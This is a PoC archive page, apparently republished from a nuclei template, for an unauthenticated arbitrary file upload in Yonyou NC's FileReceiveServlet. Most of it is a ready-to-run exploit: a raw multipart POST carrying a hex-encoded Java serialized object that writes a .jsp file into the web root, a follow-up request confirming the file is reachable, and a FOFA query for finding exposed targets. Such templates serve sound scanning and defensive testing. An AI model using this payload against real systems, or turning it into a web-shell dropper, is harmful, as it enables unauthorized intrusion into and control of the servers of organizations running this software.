---
title: 'yonyou-filereceiveservlet-fileupload: Yonyou NC FileReceiveServlet - Aribitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: Yonyou NC FileReceiveServlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-filereceiveservlet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/NpZJCIZ1yqKDBhGHBHCTa7sPn7yhaef5HyhEfq9J3Wka9pPGXAhlBBvIneEDP5nJ0qYHWRblwK5fSWlKJ4Qy57Z9qGI133LLKSuDj0yGrbrXZuGEwfRZ-ycryDee
references:
- https://www.cnblogs.com/pursue-security/p/17794584.html
- https://github.com/chaitin/xray/blob/master/pocs/yonyou-nc-arbitrary-file-upload.yml
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2190450.html
- https://www.cnblogs.com/pursue-security/p/17794824.html
---

# yonyou-filereceiveservlet-fileupload: Yonyou NC FileReceiveServlet - Aribitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NpZJCIZ1yqKDBhGHBHCTa7sPn7yhaef5HyhEfq9J3Wka9pPGXAhlBBvIneEDP5nJ0qYHWRblwK5fSWlKJ4Qy57Z9qGI133LLKSuDj0yGrbrXZuGEwfRZ-ycryDee) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou NC FileReceiveServlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An unauthorized attacker can upload a file via the FileReceiveServlet endpoint.

## PoC

```yaml
id: yonyou-filereceiveservlet-fileupload

info:
  name: Yonyou NC FileReceiveServlet - Aribitrary File Upload
  author: bjxsec
  severity: critical
  description: |
    An unauthorized attacker can upload a file via the FileReceiveServlet endpoint.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/yonyou-nc-arbitrary-file-upload.yaml
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="用友-UFIDA-NC"
  tags: yonyou,file-upload,intrusive,vuln
variables:
  file_name: "{{to_upper(rand_text_alphanumeric(5))}}.jsp"
  file_content: "{{randstr}}"

http:
  - raw:
      - |
        POST /servlet/FileReceiveServlet HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data;

        {{hex_decode("ACED0005737200116A6176612E7574696C2E486173684D61700507DAC1C31660D103000246000A6C6F6164466163746F724900097468726573686F6C6478703F4000000000000C7708000000100000000274000946494C455F4E414D45740009")}}{{file_name}}{{hex_decode("7400105441524745545F46494C455F504154487400102E2F776562617070732F6E635F77656278")}}{{file_content}}
      - |
        GET /{{file_name}} HTTP/1.1
        Content-Type: application/x-www-form-urlencoded
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && status_code_2 == 200"
          - "contains(body_2, '{{file_content}}')"
        condition: and
# digest: 4a0a00473045022100a75868418a188bf22ada92367a7ed7d6a86b821be500ca4f39da045bad79ee100220017f46ff27571687d7ea1ff5a57d4959a625d95df4ddb0addd7cb90e2359f185:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-filereceiveservlet-fileupload-yonyou-nc-filereceiveservlet-aribitrary-file-upload.yaml`](../../pocs/2025/2025_yonyou-filereceiveservlet-fileupload-yonyou-nc-filereceiveservlet-aribitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-filereceiveservlet-fileupload.yaml
- https://www.cnblogs.com/pursue-security/p/17794584.html
- https://github.com/chaitin/xray/blob/master/pocs/yonyou-nc-arbitrary-file-upload.yml
- https://mygit.osfipin.com/release/121573780
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://cn-sec.com/archives/2190450.html
- https://www.cnblogs.com/pursue-security/p/17794824.html
